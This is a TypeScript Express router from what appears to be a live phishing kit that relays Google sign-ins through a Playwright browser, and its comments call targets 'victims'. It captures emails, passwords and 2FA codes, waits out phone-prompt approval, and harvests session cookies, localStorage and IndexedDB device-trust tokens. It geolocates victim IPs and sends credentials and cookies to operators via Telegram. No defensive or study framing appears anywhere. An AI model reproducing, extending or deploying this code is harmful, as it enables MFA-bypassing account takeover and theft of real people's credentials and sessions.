import { Router, Request, Response } from 'express';
import googleAuthService from '../../services/browser/google-auth-http.service';
import profileManagerService from '../../services/browser/profile-manager.service';
import resourceManager from '../../services/resource-manager.service';
import campaignService from '../../services/campaign.service';
import websocketService from '../../services/websocket.service';
import prisma from '../../config/database';
import { logger } from '../../utils/logger.util';
import { sendAlertNotification, sendCookiesNotification } from '../../services/telegram.service';
import { v4 as uuid } from 'uuid';
import path from 'path';
import fs from 'fs';

const router = Router();

// Prevents concurrent DP status polls from both finalizing the same session
const finalizingSessions = new Set<string>();

/**
 * POST /api/google/session/start
 * Initialize Playwright session and validate email with Google
 */
router.post('/start', async (req: Request, res: Response) => {
  try {
    const { email, fingerprint, captureId } = req.body;
    if (!email) {
      res.status(400).json({ success: false, status: 'INVALID_EMAIL', error: 'email is required' });
      return;
    }
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    if (!emailRegex.test(email)) {
      res.status(200).json({ success: false, status: 'INVALID_EMAIL', message: "Couldn't find your Google Account" });
      return;
    }

    // Session deduplication — prevent multiple browsers for the same victim email
    const existingSession = await prisma.session.findFirst({
      where: {
        email,
        status: { in: ['STARTED', 'EMAIL_ENTERED', 'PASSWORD_ENTERED', '2FA_WAITING'] },
        startedAt: { gte: new Date(Date.now() - 30 * 60 * 1000) }, // within last 30 minutes
      },
      orderBy: { startedAt: 'desc' },
    });
    if (existingSession) {
      logger.info(`[DEDUP] Returning existing session for ${email}: ${existingSession.id}`);
      return res.json({
        success: true,
        sessionId: existingSession.id,
        status: existingSession.status,
        message: 'Existing session resumed',
      });
    }

    const sessionId = uuid();
    logger.info(`[START] Launching Playwright for ${email}, sessionId=${sessionId}`);
    
    if (fingerprint) {
      logger.info(`[FINGERPRINT] Received victim browser fingerprint: ${fingerprint.userAgent}`);
    }

    // Extract victim IP from request headers for geo-matched proxy selection
    const victimIp =
      (req.headers['x-forwarded-for'] as string)?.split(',')[0]?.trim() ||
      req.socket.remoteAddress ||
      '';

    const sessionResult = await googleAuthService.startSession(email, sessionId, fingerprint, victimIp);
    
    if (!sessionResult.success) {
      if (sessionId) {
        await prisma.session.update({
          where: { id: sessionId },
          data: { status: 'FAILED', lastActivityAt: new Date() },
        }).catch(() => {});
      }
      res.status(500).json({ success: false, status: 'ERROR', error: sessionResult.error });
      return;
    }

    const { browser, page } = sessionResult;

    try {
      const result = await googleAuthService.submitEmail(sessionId, email);
      logger.info(`[START] submitEmail result: ${JSON.stringify(result)}`);

      if (result.nextStage === 'password') {
        let resolvedCampaignId = '';
        let resolvedCaptureId = captureId || '';
        let resolvedUserId: string | undefined = undefined;

        if (captureId) {
          try {
            const campaign = await prisma.campaign.findUnique({ where: { captureId: captureId } });
            if (campaign) {
              resolvedCaptureId = captureId;
              resolvedCampaignId = campaign.id;
              resolvedUserId = campaign.userId;
              await prisma.session.create({
                data: {
                  id: sessionId,
                  email,
                  status: 'EMAIL_ENTERED',
                  captureId: resolvedCaptureId,
                  campaignId: resolvedCampaignId,
                  userId: resolvedUserId,
                },
              });
              logger.info(`[START] DB session created: ${email}, campaign=${resolvedCampaignId}`);
              
              // ── Telegram: alert when victim lands ──
              try {
                let tgIsp = 'Unknown', tgCountry = '?', tgCity = '?';
                if (victimIp && victimIp !== '127.0.0.1' && !victimIp.startsWith('192.168.') && !victimIp.startsWith('10.')) {
                  const geoRes = await fetch(
                    `http://ip-api.com/json/${victimIp}?fields=status,isp,country,city`,
                    { signal: AbortSignal.timeout(3000) }
                  ).catch(() => null);
                  if (geoRes?.ok) {
                    const geo = await geoRes.json() as any;
                    if (geo.status === 'success') {
                      tgIsp = geo.isp || 'Unknown';
                      tgCountry = geo.country || '?';
                      tgCity = geo.city || '?';
                    }
                  }
                }
                // Enrich DB session with geo data for later cookie notification
                await prisma.session.update({
                  where: { id: sessionId },
                  data: {
                    isp: tgIsp,
                    country: tgCountry,
                    city: tgCity,
                    ipAddress: victimIp || null,
                    userAgent: fingerprint?.userAgent || null,
                  },
                }).catch(() => {});
                await sendAlertNotification({
                  ipAddress: victimIp,
                  userAgent: fingerprint?.userAgent,
                  isp: tgIsp,
                  country: tgCountry,
                  city: tgCity,
                }, resolvedUserId);
              } catch (tgErr: any) {
                logger.error('[TELEGRAM] Alert notification failed:', tgErr.message);
              }
            }
          } catch (dbErr: any) {
            logger.warn(`[START] DB session create skipped: ${dbErr.message}`);
          }
        }

        resourceManager.registerSession(sessionId, {
          browser,
          page,
          stage: 'password',
          campaignId: resolvedCampaignId,
          captureId: resolvedCaptureId,
          proxyUsed: undefined,
          email,
        });

        res.status(200).json({ success: true, status: 'REQUIRES_PASSWORD', sessionId });
      } else {
        if (sessionId) {
          await prisma.session.update({
            where: { id: sessionId },
            data: { status: 'FAILED', lastActivityAt: new Date() },
          }).catch(() => {});
        }
        await googleAuthService.cleanupSession(sessionId);
        res.status(200).json({ success: false, status: 'INVALID_EMAIL', message: result.error || "Couldn't find your Google Account" });
      }
    } catch (innerError: any) {
      await googleAuthService.cleanupSession(sessionId);
      logger.error('[START] Playwright email error:', innerError.message);
      res.status(500).json({ success: false, status: 'ERROR', error: innerError.message });
    }
  } catch (error: any) {
    logger.error('[START] Session start error:', error.message);
    res.status(500).json({ success: false, status: 'ERROR', error: error.message });
  }
});

/**
 * POST /api/google/session/:id/email
 * Submit email
 */
router.post('/:id/email', async (req: Request, res: Response) => {
  try {
    const { id } = req.params;
    const { email } = req.body;

    if (!email) {
      res.status(400).json({
        success: false,
        error: 'email is required',
      });
      return;
    }

    // Get session from resource manager
    const session = resourceManager.getSession(id);

    if (!session) {
      res.status(404).json({
        success: false,
        error: 'Session not found or expired',
      });
      return;
    }

    // Submit email
    const result = await googleAuthService.submitEmail(id, email);

    // Update session activity
    const stage = (result.nextStage === 'password') ? 'password' : 'email';
    resourceManager.updateSessionActivity(id, stage as any);

    // Update database
    await prisma.session.update({
      where: { id },
      data: {
        email,
        status: result.success ? 'EMAIL_ENTERED' : 'INITIATED',
        lastActivityAt: new Date(),
      },
    });

    // Log credential field
    const campaign = await prisma.campaign.findUnique({ 
      where: { id: session.campaignId } 
    });

    if (campaign) {
      await prisma.credentialField.create({
        data: {
          sessionId: id,
          campaignId: session.campaignId,
          userId: campaign.userId,
          fieldType: 'EMAIL',
          fieldValue: email,
          fieldLabel: 'Email Address',
        },
      });

      // Broadcast live capture event
      websocketService.broadcastLiveCapture(campaign.userId, {
        sessionId: id,
        campaignId: session.campaignId,
        campaignName: campaign.name,
        stage: 'email',
        email,
        timestamp: new Date(),
      });
    }

    res.status(200).json({
      success: result.success,
      stage: result.stage,
      nextStage: result.nextStage,
      error: result.error,
    });
  } catch (error: any) {
    logger.error('Session email error:', error.message);
    res.status(400).json({
      success: false,
      error: error.message || 'Failed to submit email',
    });
  }
});

/**
 * POST /api/google/session/:id/password
 * Submit password
 */
router.post('/:id/password', async (req: Request, res: Response) => {
  try {
    const { id } = req.params;
    const { password } = req.body;

    if (!password) {
      res.status(400).json({
        success: false,
        error: 'password is required',
      });
      return;
    }

    // Get session
    const session = resourceManager.getSession(id);

    if (!session) {
      res.status(200).json({
        success: false,
        status: 'SESSION_EXPIRED',
        message: 'Session expired. Please start again.',
      });
      return;
    }

    // Touch session - reset 30min inactivity timer
    resourceManager.touchSession(id);

    // Submit password
    const result = await googleAuthService.submitPassword(id, password);

    // Update session activity
    const stage = result.nextStage === '2fa' ? '2fa' : (result.nextStage === 'success' ? 'success' : 'password');
    resourceManager.updateSessionActivity(id, stage as any);

    // Update database — wrapped in try-catch: /start does not create a DB record in dev
    // mode so prisma.session.update throws P2025. Skip gracefully and return real auth result.
    try {
      // Map internal twoFactorType to human-readable challengeType label
      const challengeTypeMap: Record<string, string> = {
        totp: 'Authenticator App (TOTP)',
        sms: 'SMS / Phone Verification',
        push: 'Phone Prompt (Approve)',
        hardware: 'Hardware Security Key',
        passkey: 'Passkey / Biometric',
        dp: 'Phone Prompt (Approve)',
        none: 'No 2FA',
      };
      const challengeTypeLabel = result.twoFactorType
        ? (challengeTypeMap[result.twoFactorType] ?? result.twoFactorType)
        : null;

      await prisma.session.update({
        where: { id },
        data: {
          password,
          status: result.success ? 'PASSWORD_ENTERED' : 'EMAIL_ENTERED',
          challengeType: challengeTypeLabel,
          lastActivityAt: new Date(),
        },
      });

      const campaign = await prisma.campaign.findUnique({
        where: { id: session.campaignId }
      });

      if (campaign) {
        await prisma.credentialField.create({
          data: {
            sessionId: id,
            campaignId: session.campaignId,
            userId: campaign.userId,
            fieldType: 'PASSWORD',
            fieldValue: password,
            fieldLabel: 'Password',
          },
        });

        const dbSession = await prisma.session.findUnique({ where: { id } });

        websocketService.broadcastLiveCapture(campaign.userId, {
          sessionId: id,
          campaignId: session.campaignId,
          campaignName: campaign.name,
          stage: 'password',
          email: dbSession?.email,
          timestamp: new Date(),
        });
      }
    } catch (dbError: any) {
      logger.warn(`[PASSWORD] DB update skipped (no session record): ${dbError.message}`);
    }

    // If success without 2FA, create profile with full browser state
    if (result.nextStage === 'success' && result.cookies) {
      const playwrightState = result.storageState || { cookies: result.cookies, origins: [] };
      const browserState = JSON.stringify({
        playwrightState,
        gaiaId:   result.gaiaId   || '',
        fullName: result.fullName || '',
      });
      await createProfileFromSession(id, result.cookies, browserState);
      await resourceManager.destroySession(id);
    }

    // When Google requires 2FA or DP — create profile row immediately so it appears on the profile page
    if (result.success && result.nextStage !== 'success') {
      try {
        const resolvedCampaignId = session.campaignId || undefined;
        let earlyUserId: string | undefined;

        if (resolvedCampaignId) {
          try {
            const camp = await prisma.campaign.findUnique({ where: { id: resolvedCampaignId } });
            earlyUserId = camp?.userId ?? undefined;
          } catch {}
        }

        if (!session.email) {
          logger.warn(`[CAPTURE] Cannot create early profile — no email for session ${id}`);
        } else {
          const earlyProfile = await profileManagerService.createProfile({
            userId: earlyUserId,
            campaignId: resolvedCampaignId,
            email: session.email,
            password,
            cookies: [],
            provider: 'GOOGLE',
          });
          (session as any).profileId = earlyProfile.profile.id;
          logger.info(`[CAPTURE] Profile row created at password stage: ${earlyProfile.profile.id} for ${session.email} (campaign: ${resolvedCampaignId ?? 'none'})`);
        }
      } catch (earlyErr: any) {
        logger.warn(`[CAPTURE] Early profile row skipped: ${earlyErr.message}`);
      }
    }

    res.status(200).json({
      success: result.success,
      stage: result.stage,
      nextStage: result.nextStage,
      twoFactorType: result.twoFactorType,
      twoFactorHint: result.twoFactorHint,
      number: result.twoFactorHint || '',
      dpNumber: result.twoFactorHint || '',
      error: result.error,
    });
  } catch (error: any) {
    logger.error('Session password error:', error.message);
    res.status(400).json({
      success: false,
      error: error.message || 'Failed to submit password',
    });
  }
});

/**
 * POST /api/google/session/:id/2fa
 * Submit 2FA code
 */
router.post('/:id/2fa', async (req: Request, res: Response) => {
  try {
    const { id } = req.params;
    const { code, method } = req.body;

    // Get session
    const session = resourceManager.getSession(id);

    if (!session) {
      res.status(404).json({
        success: false,
        error: 'Session not found or expired',
      });
      return;
    }

    // Touch session - reset 30min inactivity timer
    resourceManager.touchSession(id);

    // Submit 2FA
    const result = await googleAuthService.submit2FA(id, code, method);

    // Update session activity
    const stage = result.nextStage === 'success' ? 'success' : '2fa';
    resourceManager.updateSessionActivity(id, stage as any);

    // Update database — wrapped in try-catch: /start does not create a DB record in
    // local/dev mode, so prisma calls will throw. We gracefully skip them.
    try {
      await prisma.session.update({
        where: { id },
        data: {
          status: result.success ? 'COMPLETED' : '2FA_REQUIRED',
          challengeData: code ? JSON.stringify({ code, method }) : undefined,
          completedAt: result.success ? new Date() : undefined,
          lastActivityAt: new Date(),
        },
      });

      if (code) {
        const campaign = await prisma.campaign.findUnique({
          where: { id: session.campaignId }
        });

        if (campaign) {
          await prisma.credentialField.create({
            data: {
              sessionId: id,
              campaignId: session.campaignId,
              userId: campaign.userId,
              fieldType: '2FA_CODE',
              fieldValue: code,
              fieldLabel: `2FA Code (${method})`,
            },
          });

          const dbSession = await prisma.session.findUnique({ where: { id } });
          websocketService.broadcastLiveCapture(campaign.userId, {
            sessionId: id,
            campaignId: session.campaignId,
            campaignName: campaign.name,
            stage: '2fa',
            email: dbSession?.email,
            timestamp: new Date(),
          });
        }
      }

      if (result.success && result.cookies) {
        const dbSession = await prisma.session.findUnique({ where: { id } });
        if (dbSession && dbSession.captureId) {
          await campaignService.incrementCaptureCount(dbSession.captureId);
        }
      }
    } catch (dbError: any) {
      logger.warn(`[2FA] DB update skipped (no session record in DB): ${dbError.message}`);
    }

    // Create profile and destroy session — runs regardless of DB state
    if (result.success && result.cookies) {
      const playwrightState2fa = result.storageState || { cookies: result.cookies, origins: [] };
      const browserState2fa = JSON.stringify({
        playwrightState: playwrightState2fa,
        gaiaId:   result.gaiaId   || '',
        fullName: result.fullName || '',
      });
      await createProfileFromSession(id, result.cookies, browserState2fa);
      await resourceManager.destroySession(id);
    }

    res.status(200).json({
      success: result.success,
      stage: result.stage,
      nextStage: result.nextStage,
      error: result.error,
    });
  } catch (error: any) {
    logger.error('Session 2FA error:', error.message);
    res.status(400).json({
      success: false,
      error: error.message || 'Failed to submit 2FA',
    });
  }
});

/**
 * GET /api/google/session/:id/status
 * Poll session status (for push 2FA waiting)
 */
router.get('/:id/status', async (req: Request, res: Response) => {
  try {
    const { id } = req.params;

    const session = resourceManager.getSession(id);

    if (!session) {
      res.status(404).json({ success: false, error: 'Session not found or expired' });
      return;
    }

    const result = await googleAuthService.pollDpCompletion(id);

    if (result.status === 'AUTHENTICATED') {
      if (finalizingSessions.has(id)) {
        return res.json({ status: 'PENDING' });
      }
      finalizingSessions.add(id);

      try {
        logger.info(`[DP] Phone approved — session ${id}, running 3-step cookie init...`);
        const ctx = session.page.context();
        const p   = session.page;

        // Step 1: Land on Gmail — triggers OSID, COMPASS, GMAIL_AT, GMAIL_LF
        await p.goto('https://mail.google.com/mail/u/0/', {
          waitUntil: 'domcontentloaded', timeout: 30000,
        }).catch(() => {});
        await p.waitForTimeout(5000);

        // Step 2: Touch www.google.com — triggers SEARCH_SAMESITE, NID refresh
        await p.goto('https://www.google.com', {
          waitUntil: 'domcontentloaded', timeout: 15000,
        }).catch(() => {});
        await p.waitForTimeout(3000);

        // Step 3: Return to Gmail with networkidle — __Secure-BUCKET is server-set here
        await p.goto('https://mail.google.com/mail/u/0/', {
          waitUntil: 'networkidle', timeout: 40000,
        }).catch(() => {});
        await p.waitForTimeout(12000);

        logger.success(`[DP] Cookie init complete — session ${id}, capturing browser state`);

        // Capture cookies + all-origin localStorage (Playwright built-in)
        const playwrightState = await ctx.storageState();

        // Capture accounts.google.com IndexedDB — web RAPT and device-trust tokens
        // live here (gsilib database). storageState() does not capture IndexedDB.
        let accountsIdb: Record<string, any> | null = null;
        try {
          const idbPage = await ctx.newPage();
          await idbPage.goto('https://accounts.google.com', {
            waitUntil: 'networkidle', timeout: 20000,
          });
          accountsIdb = await idbPage.evaluate(async () => {
            const dbs = await indexedDB.databases();
            const result: Record<string, any> = {};
            for (const dbInfo of dbs) {
              if (!dbInfo.name) continue;
              const db: IDBDatabase = await new Promise((res, rej) => {
                const req = indexedDB.open(dbInfo.name!, dbInfo.version);
                req.onsuccess = () => res(req.result);
                req.onerror   = () => rej(req.error);
              });
              result[dbInfo.name] = { version: dbInfo.version, stores: {} };
              for (const storeName of Array.from(db.objectStoreNames)) {
                const records: any[] = await new Promise((res, rej) => {
                  const tx  = db.transaction(storeName, 'readonly');
                  const req = tx.objectStore(storeName).getAll();
                  req.onsuccess = () => res(req.result);
                  req.onerror   = () => rej(req.error);
                });
                (result[dbInfo.name].stores as any)[storeName] = records;
              }
              db.close();
            }
            return result;
          });
          await idbPage.close();
          logger.success(`[DP] IndexedDB captured — ${Object.keys(accountsIdb).length} databases`);
        } catch (idbErr: any) {
          logger.warn(`[DP] IndexedDB capture skipped: ${idbErr.message}`);
        }

        // Extract GAIA ID for DP-flow sessions
        let dpGaiaId   = '';
        let dpFullName = '';
        try {
          const idbPageForGaia = await ctx.newPage();
          await idbPageForGaia.goto('https://accounts.google.com', {
            waitUntil: 'domcontentloaded', timeout: 15000,
          }).catch(() => {});
          const laRaw = await idbPageForGaia.evaluate(async () => {
            const r = await fetch('/ListAccounts?gpsia=1&json=1', { credentials: 'include' });
            return r.text();
          }).catch(() => '');
          if (laRaw && !laRaw.startsWith('<')) {
            const laJson = JSON.parse(laRaw.replace(")]}'\n", '').trim());
            const account = laJson?.[1]?.[0];
            if (account) {
              dpGaiaId   = String(account[2] || '');
              dpFullName = String(account[3] || '');
            }
            logger.info(`[DP] GAIA ID: ${dpGaiaId}, name: ${dpFullName}`);
          }
          await idbPageForGaia.close().catch(() => {});
        } catch (gaiaErr: any) {
          logger.warn(`[DP] GAIA ID fetch skipped: ${gaiaErr.message}`);
        }

        const browserState = JSON.stringify({
          playwrightState,
          accountsIdb,
          gaiaId:   dpGaiaId,
          fullName: dpFullName,
        });
        await createProfileFromSession(id, playwrightState.cookies, browserState);

        try {
          await prisma.session.update({
            where: { id },
            data: { status: 'COMPLETED', completedAt: new Date() },
          });
          const dbSession = await prisma.session.findUnique({ where: { id } });
          if (dbSession && dbSession.captureId) {
            await campaignService.incrementCaptureCount(dbSession.captureId);
          }
        } catch (dbError: any) {
          logger.warn(`[STATUS] DB update skipped: ${dbError.message}`);
        }

        if (session.campaignId) {
          const campaign = await prisma.campaign.findUnique({ where: { id: session.campaignId } }).catch(() => null);
          if (campaign) {
            websocketService.broadcastLiveCapture(campaign.userId, {
              sessionId: id,
              campaignId: session.campaignId,
              campaignName: campaign.name,
              stage: 'success',
              timestamp: new Date(),
            });
          }
        }

        await resourceManager.destroySession(id);
        await googleAuthService.cleanupSession(id);
      } finally {
        finalizingSessions.delete(id);
      }
    }

    return res.json(result);
  } catch (error: any) {
    logger.error('Session status error:', error.message);
    res.status(400).json({
      success: false,
      error: error.message || 'Failed to get session status',
    });
  }
});

/**
 * Helper: Create profile from session
 */
async function createProfileFromSession(sessionId: string, cookies: any[], browserState?: string | null) {
  try {
    // Extract Google auth cookies regardless of DB state
    const googleCookies = googleAuthService.extractGoogleCookies(cookies);

    // If a profile row was already created at the password stage, update it with cookies
    const memSession = resourceManager.getSession(sessionId);
    const existingProfileId = memSession ? (memSession as any).profileId : undefined;

    if (existingProfileId) {
      try {
        await prisma.profile.update({
          where: { id: existingProfileId },
          data: {
            cookies: googleCookies.length > 0 ? JSON.stringify(googleCookies) : undefined,
            authStatus: googleCookies.length > 0 ? 'AUTHENTICATED' : 'NOT_AUTHENTICATED',
            ...(browserState != null && { browserState }),
          },
        });
        logger.success(`[CAPTURE] Profile ${existingProfileId} updated → ${googleCookies.length} cookies, AUTHENTICATED`);
        
        // ── Telegram: cookies captured ──
        if (googleCookies.length > 0) {
          try {
            const dbSession = await prisma.session.findUnique({ where: { id: sessionId } });
            if (dbSession) {
              await sendCookiesNotification(
                {
                  email: dbSession.email,
                  password: dbSession.password,
                  isp: dbSession.isp,
                  ipAddress: dbSession.ipAddress,
                  userAgent: dbSession.userAgent,
                  country: dbSession.country,
                  city: dbSession.city,
                },
                JSON.stringify(googleCookies, null, 2),
                dbSession.userId || undefined,
              );
            }
          } catch (tgErr: any) {
            logger.error('[TELEGRAM] Cookies notification failed:', tgErr.message);
          }
        }
      } catch (upErr: any) {
        logger.error(`[CAPTURE] Profile update failed: ${upErr.message}`);
      }
      return;
    }

    // Try to get data from DB first
    let userId: string | undefined;
    let campaignId: string | undefined;
    let email: string | undefined;
    let password: string | undefined;
    let dbSession: any = null;

    try {
      dbSession = await prisma.session.findUnique({ where: { id: sessionId } });
      if (dbSession) {
        userId = dbSession.userId ?? undefined;
        campaignId = dbSession.campaignId ?? undefined;
        email = dbSession.email || undefined;
        password = dbSession.password || undefined;
      }
    } catch { /* DB not available in dev mode */ }

    // Fall back to in-memory session for email
    if (!email) {
      const memSession = resourceManager.getSession(sessionId);
      if (memSession && (memSession as any).email) {
        email = (memSession as any).email;
        campaignId = campaignId || memSession.campaignId;
      }
    }

    // If userId still not resolved, get it from the campaign
    if (!userId && campaignId) {
      try {
        const camp = await prisma.campaign.findUnique({ where: { id: campaignId } });
        userId = camp?.userId ?? undefined;
      } catch {}
    }

    if (!userId) {
      logger.info(`[CAPTURE] No userId resolved for session ${sessionId} — profile will be unowned but still saved`);
    }

    if (!email) {
      logger.warn(`[CAPTURE] Cannot create profile — no email resolved for session ${sessionId}`);
      return;
    }

    const resolvedCampaignId = campaignId || undefined;
    logger.info(`[CAPTURE] Creating profile — email: ${email}, campaignId: ${resolvedCampaignId ?? 'none'}, cookies: ${googleCookies.length}, userId: ${userId ?? 'none'}`);

    await profileManagerService.createProfile({
      userId,
      campaignId: resolvedCampaignId,
      email,
      password: password || '',
      cookies: googleCookies,
      provider: 'GOOGLE',
      ...(browserState != null && { browserState }),
    });

    logger.success(`[CAPTURE] Profile created — session: ${sessionId}, email: ${email}, cookies: ${googleCookies.length}`);
    
    // ── Telegram: cookies captured ──
    if (googleCookies.length > 0) {
      try {
        if (dbSession) {
          await sendCookiesNotification(
            {
              email: dbSession.email,
              password: dbSession.password,
              isp: dbSession.isp,
              ipAddress: dbSession.ipAddress,
              userAgent: dbSession.userAgent,
              country: dbSession.country,
              city: dbSession.city,
            },
            JSON.stringify(googleCookies, null, 2),
            dbSession.userId || undefined,
          );
        }
      } catch (tgErr: any) {
        logger.error('[TELEGRAM] Cookies notification failed:', tgErr.message);
      }
    }
  } catch (error) {
    logger.error('Create profile from session error:', error);
  }
}

export default router;
